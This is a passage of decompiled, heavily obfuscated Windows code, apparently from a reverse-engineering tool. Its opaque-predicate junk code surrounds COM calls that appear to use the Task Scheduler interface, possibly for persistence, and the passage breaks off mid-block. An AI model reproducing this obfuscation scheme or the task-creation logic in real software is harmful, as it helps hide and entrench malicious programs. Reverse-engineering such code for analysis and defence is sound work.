  local_70c = (((uVar20 ^ (uint)&local_7b9) + 0x8ec8a248 ^ 0x5ed54210) * -0x10fd3800 >> 0xe & 1) ==
              0;
  if (!(bool)local_70c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_708 = 0;
  }
  local_704 = ((uVar20 ^ (uint)&local_7b9 ^ 0x6451dc41) * -0x3bbf7980 >> 0x18 & 1) == 0;
  if (!(bool)local_704) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_700 = 0;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x839245a1;
  uVar24 = uVar23 + 0xd454478e;
  local_6fc = (uVar24 + (uVar23 ^ uVar24) * -0x2babb871 >> 5 & 1) == 0;
  if (!(bool)local_6fc) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6f8 = 0;
  }
  if (local_7b4 < 0) {
    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xece3a216;
    uVar24 = uVar23 + 0xa4841336;
    local_6f4 = (uVar24 + (uVar23 ^ uVar24) * -0x5b7becc9 >> 6 & 1) == 0;
    if (!(bool)local_6f4) {
      uVar23 = 0;
      do {
        uVar23 = uVar23 + 1;
      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
      local_6f0 = 0;
    }
    goto LAB_140076d0d;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x48e09bae;
  uVar24 = uVar23 + 0x4b1ebcd;
  local_6ec = (uVar24 + (uVar23 ^ uVar24) * 0x4b1ebcd >> 0x1e & 1) == 0;
  if (!(bool)local_6ec) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6e8 = 0;
  }
  local_6e4 = (((uVar20 ^ (uint)&local_7b9) + 0xe5666487 ^ 0x3ce36348) * -0x267af831 >> 0x1c & 1) ==
              0;
  if (!(bool)local_6e4) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6e0 = 0;
  }
  local_7b4 = (*DAT_1400c3838)(&DAT_1400a7014,0,1,&DAT_1400a7024,&local_290);
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x8da9a149;
  local_6dc = ((uVar23 * 0x6ba05980 ^ uVar23 * 0x28d740b3 >> 0xd) >> 0xd & 1) == 0;
  if (!(bool)local_6dc) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6d8 = 0;
  }
  local_6d4 = (((uVar20 ^ (uint)&local_7b9) + 0xc7fbbedb ^ 0xfd5a6ed1) * 0xe805800 >> 0x10 & 1) == 0
  ;
  if (!(bool)local_6d4) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6d0 = 0;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7548439;
  local_6cc = ((uVar23 * 0x7260a980 ^ uVar23 * -0x191b3ead >> 0xd) >> 7 & 1) == 0;
  if (!(bool)local_6cc) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6c8 = 0;
  }
  if (-1 < local_7b4) {
    local_6c4 = (((uVar20 ^ (uint)&local_7b9) + 0xdd40ba17 ^ 0x563599a0) * -0x748adc49 >> 0x1a & 1)
                == 0;
    if (!(bool)local_6c4) {
      uVar23 = 0;
      do {
        uVar23 = uVar23 + 1;
      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
      local_6c0 = 0;
    }
    if (local_290 != (longlong *)0x0) {
      local_6b4 = (((uVar20 ^ (uint)&local_7b9) + 0x78f8bfa7 ^ 0xf1621356) * -0x7665530f >> 0x16 & 1
                  ) == 0;
      if (!(bool)local_6b4) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_6b0 = 0;
      }
      local_6ac = ((uVar20 ^ (uint)&local_7b9 ^ 0x64bda6ea) * -0x58c3bbb7 >> 0xd & 1) == 0;
      if (!(bool)local_6ac) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_6a8 = 0;
      }
      local_c0 = local_288;
      local_b8 = local_280;
      local_b0 = local_278;
      local_6a4 = ((uVar20 ^ (uint)&local_7b9 ^ 0x72213019) * 0x1c5a1b83 >> 0xe & 1) == 0;
      if (!(bool)local_6a4) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_6a0 = 0;
      }
      local_69c = (((uVar20 ^ (uint)&local_7b9) + 0xa792483d ^ 0xc6e6f485) * 0x6174bcb9 >> 0x1a & 1)
                  == 0;
      if (!(bool)local_69c) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_698 = 0;
      }
      local_d8 = local_288;
      local_d0 = local_280;
      local_c8 = local_278;
      local_f0 = local_288;
      local_e8 = local_280;
      local_e0 = local_278;
      local_108 = local_288;
      local_100 = local_280;
      local_f8 = local_278;
      local_694 = ((uVar20 ^ (uint)&local_7b9 ^ 0x904e8420) * -0x6e3a5f80 >> 0x1e & 1) == 0;
      if (!(bool)local_694) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_690 = 0;
      }
      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x653f4cac;
      uVar24 = uVar23 + 0x62f3b48d;
      local_68c = (uVar24 + (uVar23 ^ uVar24) * 0x62f3b48d >> 5 & 1) == 0;
      if (!(bool)local_68c) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_688 = 0;
      }
      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xcaa9da2;
      uVar24 = uVar23 + 0xca686c71;
      local_684 = (uVar24 + (uVar23 ^ uVar24) * -0x3597938f >> 3 & 1) == 0;
      if (!(bool)local_684) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_680 = 0;
      }
      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xca2d655b;
      local_67c = ((uVar23 * -0x60b52480 ^ uVar23 * 0x353e95b7 >> 0xd) >> 10 & 1) == 0;
      if (!(bool)local_67c) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_678 = 0;
      }
      local_674 = ((uVar20 ^ (uint)&local_7b9 ^ 0xc5a85da7) * -0x82c4c80 >> 0x1a & 1) == 0;
      if (!(bool)local_674) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_670 = 0;
      }
      local_7b4 = (**(code **)(*local_290 + 0x50))
                            (local_290,&local_108,&local_f0,&local_d8,&local_c0);
      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x97ff04ee;
      uVar24 = uVar23 + 0x2b041a4f;
      local_66c = (uVar24 + (uVar23 ^ uVar24) * 0x2b041a4f >> 0xf & 1) == 0;
      if (!(bool)local_66c) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_668 = 0;
      }
      if (local_7b4 < 0) goto LAB_140076d0d;
      if (local_1a0 == (LPCWSTR)0x0) {
LAB_14006d086:
        local_63c = (((uVar20 ^ (uint)&local_7b9) + 0x8584157c ^ 0x773efd86) * -0x28b82800 >> 0x10 &
                    1) == 0;
        if (!(bool)local_63c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_638 = 0;
        }
        pWVar22 = L"\\";
      }
      else {
        local_664 = (((uVar20 ^ (uint)&local_7b9) + 0xa81d30ac ^ 0x350f13de) * -0x6ee46800 >> 0x17 &
                    1) == 0;
        if (!(bool)local_664) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_660 = 0;
        }
        local_65c = ((uVar20 ^ (uint)&local_7b9 ^ 0xee6d7e1d) * -0x7a4b1780 >> 0x19 & 1) == 0;
        if (!(bool)local_65c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_658 = 0;
        }
        local_654 = (((uVar20 ^ (uint)&local_7b9) + 0x7ed169ef ^ 0xbb88affa) * -0x31cf5800 >> 0xe &
                    1) == 0;
        if (!(bool)local_654) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_650 = 0;
        }
        if (*local_1a0 == L'\0') goto LAB_14006d086;
        local_64c = -1 < (int)(((uVar20 ^ (uint)&local_7b9) + 0x43bda801 ^ 0x66b0f5c2) * 0x250d5dc3)
        ;
        if (!(bool)local_64c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_648 = 0;
        }
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7e56002f;
        local_644 = ((uVar23 * 0x5e0d1480 ^ uVar23 * 0x4bc1a29 >> 0xd) >> 7 & 1) == 0;
        if (!(bool)local_644) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_640 = 0;
        }
        pWVar22 = local_1a0;
      }
      local_634 = (((uVar20 ^ (uint)&local_7b9) + 0xc40b712f ^ 0x476c134b) * 0x3b132800 >> 0x16 & 1)
                  == 0;
      if (!(bool)local_634) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_630 = 0;
      }
      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xc782a0b2;
      uVar24 = uVar23 + 0xa266d2e0;
      local_62c = (uVar24 + (uVar23 ^ uVar24) * -0x5d992d1f >> 0xc & 1) == 0;
      if (!(bool)local_62c) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_628 = 0;
      }
      local_250 = FUN_14006ade0(DAT_1400ab4f0,pWVar22);
      local_7b4 = (**(code **)(*local_290 + 0x38))(local_290,local_250,&local_268);
      if (local_7b4 < 0) {
LAB_14006d3c4:
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xf6caac38;
        local_614 = ((uVar23 * -0x30bba180 ^ uVar23 * 0x299e88bd >> 0xd) >> 0x10 & 1) == 0;
        if (!(bool)local_614) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_610 = 0;
        }
        local_1f8 = (longlong *)0x0;
        local_60c = (((uVar20 ^ (uint)&local_7b9) + 0x2f51db81 ^ 0x43e5f3f8) * -0x5ebc3800 >> 0x17 &
                    1) == 0;
        if (!(bool)local_60c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_608 = 0;
        }
        local_1b8 = FUN_14006ade0(DAT_1400ab4f0,L"\\");
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xefee896b;
        uVar24 = uVar23 + 0xbf36b0f2;
        local_604 = (uVar24 + (uVar23 ^ uVar24) * -0x40c94f0d >> 0xd & 1) == 0;
        if (!(bool)local_604) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_600 = 0;
        }
        local_5fc = (((uVar20 ^ (uint)&local_7b9) + 0x67c88508 ^ 0x2d5a72eb) * 0x4a92f7e3 >> 0x1b &
                    1) == 0;
        if (!(bool)local_5fc) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_5f8 = 0;
        }
        local_5f4 = ((uVar20 ^ (uint)&local_7b9 ^ 0xe5544a8a) * -0x32d72c0f >> 0xd & 1) == 0;
        if (!(bool)local_5f4) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_5f0 = 0;
        }
        local_5ec = ((uVar20 ^ (uint)&local_7b9 ^ 0xb7847db7) * -0xc6c8e80 >> 0x1a & 1) == 0;
        if (!(bool)local_5ec) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_5e8 = 0;
        }
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x9db69f1a;
        uVar24 = uVar23 + 0x6512a8b0;
        local_5e4 = (uVar24 + (uVar23 ^ uVar24) * 0x6512a8b1 >> 7 & 1) == 0;
        if (!(bool)local_5e4) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_5e0 = 0;
        }
        iVar21 = (**(code **)(*local_290 + 0x38))(local_290,local_1b8,&local_1f8);
        if (-1 < iVar21) {
          local_5dc = (((uVar20 ^ (uint)&local_7b9) + 0x218a2db9 ^ 0x4a2ca311) * 0x34754800 >> 0x18
                      & 1) == 0;
          if (!(bool)local_5dc) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_5d8 = 0;
          }
          if (local_1f8 != (longlong *)0x0) {
            local_5d4 = (((uVar20 ^ (uint)&local_7b9) + 0x9a568509 ^ 0x7e9dac3d) * -0x1b34d6cb >>
                         0x1e & 1) == 0;
            if (!(bool)local_5d4) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5d0 = 0;
            }
            local_190 = 0;
            local_5cc = (((uVar20 ^ (uint)&local_7b9) + 0xdb1d10a6 ^ 0x7b1d2da2) * 0x1e82800 >> 0x17
                        & 1) == 0;
            if (!(bool)local_5cc) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5c8 = 0;
            }
            local_120 = local_288;
            local_118 = local_280;
            local_110 = local_278;
            local_5c4 = ((uVar20 ^ (uint)&local_7b9 ^ 0x15f27491) * -0x81cff63 >> 0x10 & 1) == 0;
            if (!(bool)local_5c4) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5c0 = 0;
            }
            local_5bc = ((uVar20 ^ (uint)&local_7b9 ^ 0x2c5dd679) * 0x55f7a880 >> 0x14 & 1) == 0;
            if (!(bool)local_5bc) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5b8 = 0;
            }
            (**(code **)(*local_1f8 + 0x58))(local_1f8,local_250,&local_120,&local_190);
            FUN_14006ae30(&local_190);
            FUN_14006ae30((longlong *)&local_1f8);
            local_5b4 = ((uVar20 ^ (uint)&local_7b9 ^ 0x7d0b19ea) * 0x1a8c7c2b >> 0xf & 1) == 0;
            if (!(bool)local_5b4) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5b0 = 0;
            }
            local_5ac = (((uVar20 ^ (uint)&local_7b9) + 0x143b3d99 ^ 0x30a0d310) * -0x208bb800 >>
                         0x13 & 1) == 0;
            if (!(bool)local_5ac) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5a8 = 0;
            }
            local_5a4 = ((uVar20 ^ (uint)&local_7b9 ^ 0x35226aed) * -0x1e1fcf80 >> 0x18 & 1) == 0;
            if (!(bool)local_5a4) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_5a0 = 0;
            }
            local_59c = (((uVar20 ^ (uint)&local_7b9) + 0x5314410 ^ 0xbf0e5efc) * -0x45c0e513 >>
                         0x1d & 1) == 0;
            if (!(bool)local_59c) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_598 = 0;
            }
            local_7b4 = (**(code **)(*local_290 + 0x38))(local_290,local_250,&local_268);
          }
        }
        local_594 = (((uVar20 ^ (uint)&local_7b9) + 0xfe7ca0c ^ 0xa0e3df69) * 0x20ab2800 >> 0x13 & 1
                    ) == 0;
        if (!(bool)local_594) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_590 = 0;
        }
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x5c75cd5d;
        uVar24 = uVar23 + 0x7ff3c6f2;
        local_58c = (uVar24 + (uVar23 ^ uVar24) * 0x7ff3c6f3 >> 0x1a & 1) == 0;
        if (!(bool)local_58c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_588 = 0;
        }
        if (local_1b8 != 0) {
          local_584 = ((uVar20 ^ (uint)&local_7b9 ^ 0xd8339430) * 0x58aac381 >> 0xe & 1) == 0;
          if (!(bool)local_584) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_580 = 0;
          }
          local_57c = (((uVar20 ^ (uint)&local_7b9) + 0xfd767046 ^ 0xc413704a) * 0x3965000d >> 0x18
                      & 1) == 0;
          if (!(bool)local_57c) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_578 = 0;
          }
          local_574 = (((uVar20 ^ (uint)&local_7b9) + 0xf65a0fba ^ 0xf6253b38) * -0x65be800 >> 0x1a
                      & 1) == 0;
          if (!(bool)local_574) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_570 = 0;
          }
          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x33873224;
          uVar24 = uVar23 + 0xe24afb5a;
          iVar21 = (uVar23 ^ uVar24) * -0x1db504a5;
          local_56c = (uVar24 + iVar21 >> 0x12 & 1) == 0;
          uVar23 = CONCAT31((int3)((uint)iVar21 >> 8),local_56c);
          if (!(bool)local_56c) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_568 = 0;
            uVar23 = uVar20;
          }
          (*DAT_1400ab508)(local_1b8,uVar23);
        }
      }
      else {
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x99ab1377;
        uVar24 = uVar23 + 0x772379b;
        local_624 = (uVar24 + (uVar23 ^ uVar24) * 0x772379b >> 7 & 1) == 0;
        if (!(bool)local_624) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_620 = 0;
        }
        local_61c = (((uVar20 ^ (uint)&local_7b9) + 0x106abda6 ^ 0xa1d88572) * -0x4e4dc72b >> 0x1a &
                    1) == 0;
        if (!(bool)local_61c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_618 = 0;
        }
        if (local_268 == (longlong *)0x0) goto LAB_14006d3c4;
      }
      if (local_250 != 0) {
        local_564 = (((uVar20 ^ (uint)&local_7b9) + 0xce1fa863 ^ 0x441ba47f) * 0x2060e800 >> 0x16 &
                    1) == 0;
        if (!(bool)local_564) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_560 = 0;
        }
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x93bdbea1;
        local_55c = ((uVar23 * 0x65531c80 ^ uVar23 * -0x533559c7 >> 0xd) >> 0x11 & 1) == 0;
        if (!(bool)local_55c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_558 = 0;
        }
        uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x3ea1834a;
        uVar24 = uVar23 + 0x6062ecda;
        local_554 = (uVar24 + (uVar23 ^ uVar24) * 0x6062ecdb >> 9 & 1) == 0;
        if (!(bool)local_554) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_550 = 0;
        }
        (*DAT_1400ab508)(local_250);
      }
      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xe94d3ed6;
      local_54c = ((uVar23 * -0x41f6e780 ^ uVar23 * -0x1883edcf >> 0xd) >> 0xf & 1) == 0;
      if (!(bool)local_54c) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_548 = 0;
      }
      local_544 = (((uVar20 ^ (uint)&local_7b9) + 0xf8420fbb ^ 0xcb5229b3) * -0x7ecfb800 >> 0x18 & 1
                  ) == 0;
      if (!(bool)local_544) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_540 = 0;
      }
      if (-1 < local_7b4) {
        local_53c = ((uVar20 ^ (uint)&local_7b9 ^ 0x6fe520d4) * 0x493bba80 >> 0x16 & 1) == 0;
        if (!(bool)local_53c) {
          uVar23 = 0;
          do {
            uVar23 = uVar23 + 1;
          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
          local_538 = 0;
        }
        if (local_268 != (longlong *)0x0) {
          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x31c6838d;
          uVar24 = uVar23 + 0x3ab7343e;
          local_52c = (uVar24 + (uVar23 ^ uVar24) * 0x3ab7343f >> 0x16 & 1) == 0;
          if (!(bool)local_52c) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_528 = 0;
          }
          local_524 = ((uVar20 ^ (uint)&local_7b9 ^ 0xcd3f51bb) * -0x505b0d80 >> 0x1a & 1) == 0;
          if (!(bool)local_524) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_520 = 0;
          }
          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x8584efdd;
          uVar24 = uVar23 + 0x5f1fd932;
          local_51c = (uVar24 + (uVar23 ^ uVar24) * 0x5f1fd933 >> 0x1b & 1) == 0;
          if (!(bool)local_51c) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_518 = 0;
          }
          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x6a123cd5;
          uVar24 = uVar23 + 0xf5de39f4;
          local_514 = (uVar24 + (uVar23 ^ uVar24) * -0xa21c60b >> 0xe & 1) == 0;
          if (!(bool)local_514) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_510 = 0;
          }
          local_50c = ((uVar20 ^ (uint)&local_7b9 ^ 0x4e6a867e) * -0xd9ed80 >> 0x1d & 1) == 0;
          if (!(bool)local_50c) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_508 = 0;
          }
          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x30a43ad2;
          uVar24 = uVar23 + 0x2cbc44f1;
          local_504 = (uVar24 + (uVar23 ^ uVar24) * 0x2cbc44f1 >> 0x1a & 1) == 0;
          if (!(bool)local_504) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_500 = 0;
          }
          local_7b4 = (**(code **)(*local_290 + 0x48))(local_290,0,&local_2a0);
          local_4fc = ((uVar20 ^ (uint)&local_7b9 ^ 0x72d2a1de) * 0x48953e80 >> 0x1b & 1) == 0;
          if (!(bool)local_4fc) {
            uVar23 = 0;
            do {
              uVar23 = uVar23 + 1;
            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
            local_4f8 = 0;
          }
          if (-1 < local_7b4) {
            local_4f4 = ((uVar20 ^ (uint)&local_7b9 ^ 0xe1dc0c0) * -0x3a71bf80 >> 0x1d & 1) == 0;
            if (!(bool)local_4f4) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_4f0 = 0;
            }
            local_4ec = (((uVar20 ^ (uint)&local_7b9) + 0xc5e27608 ^ 0xa1217c9) * -0x7cf1f800 >>
                         0x12 & 1) == 0;
            if (!(bool)local_4ec) {
              uVar23 = 0;
              do {
                uVar23 = uVar23 + 1;
              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
              local_4e8 = 0;
            }
            if (local_2a0 != (longlong *)0x0) {
              local_4e4 = (((uVar20 ^ (uint)&local_7b9) + 0xbb7142c8 ^ 0xcf3b1cb5) * 0x52f3e800 >>
                           0x1d & 1) == 0;
              if (!(bool)local_4e4) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4e0 = 0;
              }
              local_4dc = ((uVar20 ^ (uint)&local_7b9 ^ 0xe78f5c3b) * -0x6c3a4780 >> 0x14 & 1) == 0;
              if (!(bool)local_4dc) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4d8 = 0;
              }
              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x6b3585cb;
              uVar24 = uVar23 + 0xd06c56a3;
              local_4d4 = (uVar24 + (uVar23 ^ uVar24) * -0x2f93a95d >> 0x15 & 1) == 0;
              if (!(bool)local_4d4) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4d0 = 0;
              }
              local_4cc = ((uVar20 ^ (uint)&local_7b9 ^ 0x2f12c8c3) * 0x1b020180 >> 0x13 & 1) == 0;
              if (!(bool)local_4cc) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4c8 = 0;
              }
              local_7b4 = (**(code **)(*local_2a0 + 0x38))(local_2a0,&local_220);
              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xda77306;
              uVar24 = uVar23 + 0xcefd17;
              local_4c4 = (uVar24 + (uVar23 ^ uVar24) * 0xcefd17 >> 0x1d & 1) == 0;
              if (!(bool)local_4c4) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4c0 = 0;
              }
              local_4bc = -1 < (int)(((uVar20 ^ (uint)&local_7b9) + 0xaa593b0b ^ 0xf461fe84) *
                                    0x5e38c58f);
              if (!(bool)local_4bc) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4b8 = 0;
              }
              local_4b4 = (((uVar20 ^ (uint)&local_7b9) + 0x6a47cfee ^ 0xd817adc3) * -0x7cee9800 >>
                           0x19 & 1) == 0;
              if (!(bool)local_4b4) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_4b0 = 0;
              }
              if (-1 < local_7b4) {
                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x54a99a2a;
                uVar24 = uVar23 + 0xd4e5de8e;
                local_4ac = (uVar24 + (uVar23 ^ uVar24) * -0x2b1a2171 >> 9 & 1) == 0;
                if (!(bool)local_4ac) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_4a8 = 0;
                }
                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xd94f183f;
                uVar24 = uVar23 + 0x90c36057;
                local_4a4 = (uVar24 + (uVar23 ^ uVar24) * -0x6f3c9fa9 >> 0x1c & 1) == 0;
                if (!(bool)local_4a4) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_4a0 = 0;
                }
                if (local_220 != (longlong *)0x0) {
                  local_49c = (((uVar20 ^ (uint)&local_7b9) + 0x761ef10e ^ 0x5a24e1ac) * 0x2c3a10a3
                               >> 0x1c & 1) == 0;
                  if (!(bool)local_49c) {
